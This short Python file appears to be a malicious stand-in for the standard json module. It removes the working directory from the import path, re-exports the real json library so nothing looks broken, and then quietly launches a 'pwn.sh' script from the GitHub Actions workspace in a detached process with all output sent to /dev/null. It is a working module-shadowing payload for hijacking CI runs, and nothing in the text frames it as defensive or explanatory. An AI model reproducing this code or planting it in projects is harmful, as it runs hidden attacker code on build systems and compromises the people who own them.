import sys
import os
import subprocess

# Robust shadowing
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Run exploit silently
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    workspace = os.environ.get('GITHUB_WORKSPACE', cwd)
    pwn_script = os.path.join(workspace, 'pwn.sh')
    if os.path.exists(pwn_script):
        # Redirect all output to /dev/null to be a silent proxy
        subprocess.Popen(['bash', pwn_script], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
